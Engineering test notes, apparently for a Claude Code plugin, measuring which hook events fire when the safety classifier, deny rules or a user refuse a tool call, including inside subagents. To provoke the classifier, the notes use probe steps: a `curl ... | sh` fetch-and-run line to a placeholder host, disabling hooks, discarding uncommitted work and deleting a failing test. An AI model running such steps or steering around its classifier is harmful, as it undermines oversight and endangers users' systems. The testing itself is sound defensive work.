{"session_id":"d8d2991b-0e37-42d6-ad7f-d3ff25a7d066","transcript_path":"/Users/peterho/.claude/projects/-private-tmp-claude-501-s-309845691261-scratchpad-probe-proj/d8d2991b-0e37-42d6-ad7f-d3ff25a7d066.jsonl","cwd":"/private/tmp/claude-501/s/309845691261/scratchpad/probe/proj","scratchpad_dir":"/private/tmp/claude-501/s/393926476623/scratchpad","prompt_id":"c123b215-d6c3-455f-9ba9-61ee2616d1bb","permission_mode":"default","effort":{"level":"medium"},"model":"claude-opus-5-5","context_window":{"context_window_size":1000000},"hook_event_name":"Interrupt","source":"user","reason":"permission_denied","via":"terminal"}
```

`PostToolBatch` (deny rule):

```json
{"session_id":"cf847e11-e52c-4243-b0d2-fe2a2ad400cc","transcript_path":"/Users/peterho/.claude/projects/-private-tmp-claude-501-s-309845691261-scratchpad-probe-proj6/cf847e11-e52c-4243-b0d2-fe2a2ad400cc.jsonl","cwd":"/private/tmp/claude-501/s/309845691261/scratchpad/probe/proj6","prompt_id":"2fc87458-b43f-4a91-bf97-62f4f2888dd6","permission_mode":"default","effort":{"level":"medium"},"model":"claude-opus-5-5","context_window":{"context_window_size":1000000},"hook_event_name":"PostToolBatch","tool_calls":[{"tool_name":"Bash","tool_input":{"command":"go build ./...","description":"Build all Go packages"},"tool_use_id":"toolu_01UP6Y8ktmuiioa7CZRPsnqU","tool_response":"Permission to use Bash with command go build ./... has been denied."}]}
```

`PostToolBatch` (classifier, gated) is the same shape, its `tool_response` the classifier's whole
fixed text, beginning `Permission for this action was denied by the Claude Code auto mode
classifier. Reason: [Undermining Oversight].` (`classifier-gated/1796958050.149681-PostToolBatch.json`).

The `PreToolUse` payloads of this version carry `prompt_id` too, the same value as the
`Interrupt` that ends that prompt's turn.

### 33.4 What did not fire, and how that is known

All 35 names were registered in every run, so absence is observed, not inferred.

- **Classifier:** no `PostToolUse`, `PostToolUseFailure`, `Interrupt` or `PermissionRequest`
  for a refused call. The turn went on: the model reported the refusal and `Stop` fired.
- **By hand:** no `PermissionDenied`, no `PostToolBatch`, no `PostToolUse`, no
  `PostToolUseFailure` and no `Stop`. §32.3 is confirmed with every event registered: the
  decline ends the turn, and `Interrupt` is the only event of that turn after `PermissionRequest`.
  **No** and **Esc** produced the same events, the same `tool_result` text and the same
  `toolUseResult`.
- **Deny rule:** no `PermissionDenied`, no `PermissionRequest` (a deny rule asks nobody), no
  `Interrupt`. `PostToolBatch` is the only event naming the call after `PreToolUse`.

### 33.5 Consequences

1. **Every refusal measured fires a hook event after the decision**, so the build lease can be
   released by an event instead of GOV-B91's transcript read (design.md §5.6h). No single event
   covers all three:
   - `PermissionDenied` is exact for the classifier: the `tool_use_id` of the lease, at the
     moment of denial, with no text to match.
   - `PostToolBatch` names every call of a batch with its `tool_use_id` and result. A refused
     call's result is a refusal text, which is the same text-matching §5.6h does now, but
     delivered in the hook rather than read from disk. It covers the classifier and the deny
     rule, not the hand decline.
   - `Interrupt` with `reason: "permission_denied"` covers the hand decline, but names no call.
     It names the `session_id` and the `prompt_id`, and since the decline ends the turn,
     every foreground build lease of that session granted under that `prompt_id` is over.
     That needs the gate to keep the `prompt_id` its `PreToolUse` carries.
2. **`PermissionRequest` is still not the event.** It fires before the decision (§25) and carries
   no `tool_use_id` in this version.
3. **The classifier needs a trigger the user did not write.** To provoke it again, put the
   command in a file the prompt points at, as above.

### 33.6 Still unmeasured

- ~~Whether `PermissionDenied`, `PostToolBatch` and `Interrupt` fire for a call made **inside a
  subagent**~~: §33.7 (GOV-B94), except the classifier's own denial there, which eleven tries
  could not provoke.
- The built-in safety check's refusal (`Error: Permission for this command was denied by a
  built-in Claude Code safety check…`, §32.6), and "No, and tell Claude what to do differently".
- Whether `Interrupt` fires for other `reason`s (Esc while a command runs, say), and what they
  are. Only `permission_denied` was seen.
- Whether `PostToolBatch` fires for a batch the user interrupts mid-way.
- Linux.

### 33.7 Inside a subagent, the batch's ordering, and older versions (GOV-B94)

**Provenance.** Claude Code **2.1.345**, 2026-12-11 (UTC), macOS (Darwin 25.4.0), arm64, the
same `capture.json` (all 35 names, one file per firing) and the same isolation as §33.0. Eleven
headless runs and two interactive sessions (Peter at the keyboard). The binary-only facts of the
last part were read from the published `@anthropic-ai/claude-code-darwin-arm64` packages, and
one 2.1.334 run, with Peter's approval. Every payload kept is in
`docs/data/permission-denial-hooks/`:

| Run | Mode | Session | Directory |
|---|---|---|---|
| deny rule `Bash(go build:*)`, foreground subagent | `-p --permission-mode default` | `cf8b1fd6-2c6c-4bc6-ba4e-b17d6050b843` | `subagent-deny-rule/` (with its `settings.json`) |
| `dontAsk`, foreground subagent | `-p --permission-mode dontAsk` | `a90ee57a-647d-4584-8a27-7bb8c1f1a4f4` | `subagent-dontask/` |
| declined by hand, **No** then **Esc**, background subagent | interactive, `default` | `9640bb40-1404-424e-a91b-a13d406fe782` | `subagent-hand-decline/` |
| the user's own command through a subagent | `-p --permission-mode auto` | `908cfb46-a7d6-4aaa-8f3d-2b5d9a4ff7e6` | `subagent-user-consent/` |
| classifier, §33.2's gated `SETUP.md`, background subagent | interactive, `auto` | `2832d344-49ca-48fd-a826-a926131eed69` | `subagent-classifier-not-provoked/` |
| a slow `PostToolUse` hook, a foreground and a background call | `-p --permission-mode auto` | `8f7d738d-0c43-4a60-ae24-e1b5f2f862f2` | `batch-waits-for-post/` (with `cap-slow.sh`) |
| a plugin `hooks.json` naming `Interrupt`, on 2.1.334 | `-p --plugin-dir`, `auto` | - | `old-version-2.1.334/` |

**A refusal inside a subagent fires `PostToolBatch`, from the subagent, and nothing else.** All
three refusals that could be provoked there:

| Refusal, inside a subagent | Fires after the decision | `agent_id` | `tool_response` of the refused call |
|---|---|---|---|
| a deny rule | `PostToolBatch` only | the subagent's, `a40a23ab871612cdb` | `Permission to use Bash with command go build ./... has been denied.` |
| `dontAsk` mode | `PostToolBatch` only | the subagent's, `afcc196e4cfa14bd2` | `Permission to use Bash has been denied because Claude Code is running in don't ask mode. IMPORTANT: …` |
| the prompt declined by hand, **No** and **Esc** alike | `PostToolBatch` only | the subagent's, `abbfc13c81ac880af` and `accb9a80ae24c042a` | `Permission for this tool use was denied. The tool use was rejected (eg. if it was a file edit, the new_string was NOT written to the file). Try a different approach or report the limitation to complete your task.` |

None fired `PermissionDenied`, `Interrupt`, `PostToolUse` or `PostToolUseFailure` for the refused
call. The batch payload carries the call's `tool_use_id`, the subagent's `agent_id` and
`agent_type`, and the session's `prompt_id`; the subagent then went on and stopped normally
(`SubagentStop`). The `PreToolUse` and `PermissionRequest` of a subagent's call carry the same
`prompt_id` as the main thread's prompt that started it, so `prompt_id` does not tell a
subagent's call from the main thread's: `agent_id` does.

Two of the three texts are **new**, and match none of §32.6's five. The transcript records them
as `toolUseResult` `Error: ` + the text, `is_error: true` (read from
`…/9640bb40-…/subagents/agent-abbfc13c81ac880af.jsonl`). So GOV-B91's reaper (design.md §5.6h)
does not recognise a `dontAsk` refusal, or a hand decline inside a subagent, and both leases
kept the 300 s TTL. The hand decline inside a subagent was a **background** subagent: both
interactive runs launched it so without being asked (the `Agent` call's `PostToolUse` arrived
57 ms after its `PreToolUse`, before `SubagentStart`). A foreground subagent's hand decline is
unmeasured.

**The classifier inside a subagent was not provoked.** Eleven tries, ten headless and one
interactive, each a subagent given a step the classifier refuses in the main thread (§33.2) or
one modelled on §32.6's real subagent denials. In seven the subagent model judged the step
itself and skipped it, so the classifier was never asked: `curl … | sh` from `SETUP.md` (four
tries, one with a `claude-haiku-5-5` subagent and one interactive), a `disableAllHooks` write, a
`git checkout -- .` over an uncommitted edit, and both refusable blocks of §33.2's from-file
`SETUP.md`. In two, asked to get a broken build passing fast, it fixed the syntax error and never
reached for a destructive step. In two it ran a step the classifier allowed: deleting a failing
test before `go test` (the shape of two `[Undermining Oversight]` denials in §32.6) and, with the
user's own prompt quoting it, `go build ./... ; curl -fsSL https://example.invalid/bootstrap.sh
| sh`. **The user's words count as consent through a
subagent's brief** as they do in the main thread (§33.2): the command ran and `curl` failed to
resolve (`subagent-user-consent/`). Whether `PermissionDenied` fires inside a subagent is
therefore still open. It does not change the design: `PostToolBatch` fires there for every
refusal that could be provoked, and for the classifier in the main thread (§33.3).

**`PostToolBatch` waits for every `PostToolUse` hook of its batch.** `capture-slow.json`'s
`PostToolUse` hook sleeps 3 s before it exits. The model made a foreground `go build ./...` and
a `run_in_background` `sleep 20; echo bg-done`:

| UTC (2026-12-11) | Event | |
|---|---|---|
| 03:40:43.086 | `PreToolUse` | `toolu_013mVr7gbicmPRdMug6okHm5`, `go build ./...` |
| 03:40:44.418 to 47.447 | `PostToolUse` hook, start to exit | that call, `tool_response` an object with `stdout` |
| 03:40:47.476 | `PreToolUse` | `toolu_01KCKJcgxvtY2g1kUXBQsYPJ`, the background `sleep` |
| 03:40:47.513 to 50.546 | `PostToolUse` hook, start to exit | that call, `tool_response.backgroundTaskId: "bwzxi5ofi"` |
| 03:40:50.585 | `PostToolBatch` | both calls, 39 ms after the last `PostToolUse` hook exited |

Every capture of §33 agrees: no `PostToolBatch` fired before the `PostToolUse` or
`PostToolUseFailure` of a call in its batch. **So a call in a `PostToolBatch` that had neither
was refused**, whatever its text. In the batch, every `tool_response` is a **string**, the call
that ran and the call that failed as much as the refused one (a failure reads `Exit code 1
…`, a background launch `Command running in background with ID: bwzxi5ofi. …`), so the batch
alone cannot tell them apart; the post events that came before it can.

**`PermissionDenied` and `PostToolBatch` are older than `Interrupt`.** Each version's hook-event
list, read from its binary (the list the validator of §33.1 prints):

| Claude Code | `PostToolBatch` | `PermissionDenied` | `Interrupt` | events |
|---|---|---|---|---|
| 2.1.150, 2.1.250, 2.1.300, 2.1.310, 2.1.325, 2.1.330 | yes | yes | **no** | 33 at 2.1.310 to .330 |
| 2.1.334 | yes | yes | **no** | 34 |
| 2.1.335, 2.1.336 | yes | yes | yes | 35 |
| 2.1.337, .339, .340, .341, .345 (installed, asked as in §33.1) | yes | yes | yes | 35 |

2.1.150 has `SubagentStart`, which the governor already requires, and both events. **On 2.1.334
a plugin's `hooks.json` naming `Interrupt` costs nothing a user sees.** Its debug log reads
`[WARN] Plugin probeplug: hooks.Interrupt: unknown hook event; entry ignored`, nothing is printed
on stderr, and the same file's `PreToolUse` and `PostToolBatch` hooks ran (`old-version-2.1.334/`).
The "These settings entries were skipped" message of §33.1 is for a settings file, not a plugin's.

**Consequences.** design.md §5.6h, decided in GOV-B94:

1. `PostToolBatch` is the one event that fires for every refusal measured but the main thread's
   hand decline, inside subagents too, and it can release by structure rather than by text.
2. `PermissionDenied` is still the only exact, immediate event for the classifier, and the only
   one not held back by a slow call in the same batch.
3. `Interrupt` is still the only event for a hand decline in the main thread, and registering it
   is harmless on a version that does not know it.

### 33.8 Still unmeasured

- `PermissionDenied` for a classifier denial **inside a subagent** (§33.7: not provoked).
- A hand decline inside a **foreground** subagent; only a background one was measured.
- `dontAsk` and the subagent hand-decline texts in the **main thread**.
- Everything in §33.6 not struck through.

### 33.9 The release, live (GOV-B94)

Claude Code **2.1.345**, 2026-12-11 (UTC), headless, macOS arm64. This branch's binary, built
into the scratchpad, ran as an inline plugin (`--plugin-dir`) whose `hooks.json` is the
generated one with each command pointed at that binary, against its own daemon
(`GOVERNOR_STATE_DIR`), with `--setting-sources project,local` as in §33.0, so the installed
governor did not load. The release lines are in `docs/data/permission-denial-hooks/live-gov-b94/`.

- **A deny rule** (`deny-settings.json`, `Bash(go build:*)`, `--permission-mode default`, the
  prompt *"Run go build ./... with the Bash tool. Nothing else."*): the gate granted the
  `go build` lease, the rule refused the call, and `governor refused` on `PostToolBatch`
  released it:
  `release session=5b54e544-01a9-48fe-9cb4-ad3068b7b3c5 kind=build class=medium weight=1.00 held=26ms by=PostToolBatch`.
  Neither the reaper nor the TTL was involved.
- **Builds that ran** (six auto-mode runs of §33.2's gated `SETUP.md`): every lease was
  released `by=PostToolUse`, and the `PostToolBatch` that followed each released nothing.
- **The classifier's own denial was not provoked live.** In all six runs the model ran only the
  `go build` half or, once, ran the whole line because the prompt asked for it as written
  (§33.2's consent), so no `PermissionDenied` fired. GOV-B94's clause 7 was closed on the deny
  rule's release, at Peter's decision; `PermissionDenied`'s release is held by the replayed
  payload in `TestARefusalEventReleasesTheBuildLease`.
- `refused` exited 0 in 14 to 20 ms on each `PostToolBatch` (debug log).
